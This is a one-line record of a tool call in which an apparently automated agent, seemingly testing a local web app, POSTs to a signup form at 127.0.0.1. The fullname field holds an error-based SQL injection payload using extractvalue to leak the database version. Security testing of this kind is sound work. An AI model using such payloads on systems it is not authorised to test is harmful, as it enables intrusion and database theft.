# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 超时10s","directly_call_identifier":"signup_error_extractvalue","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"fullname=' AND extractvalue(1,concat(0x7e,version()))--\u0026email=test@example.com\u0026password=pass","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32859/send.php"},"identifier":"signup_error_extractvalue","next_movements":[{"id":"signup_test_payloads","op":"doing"}],"server_name":"none"}
```

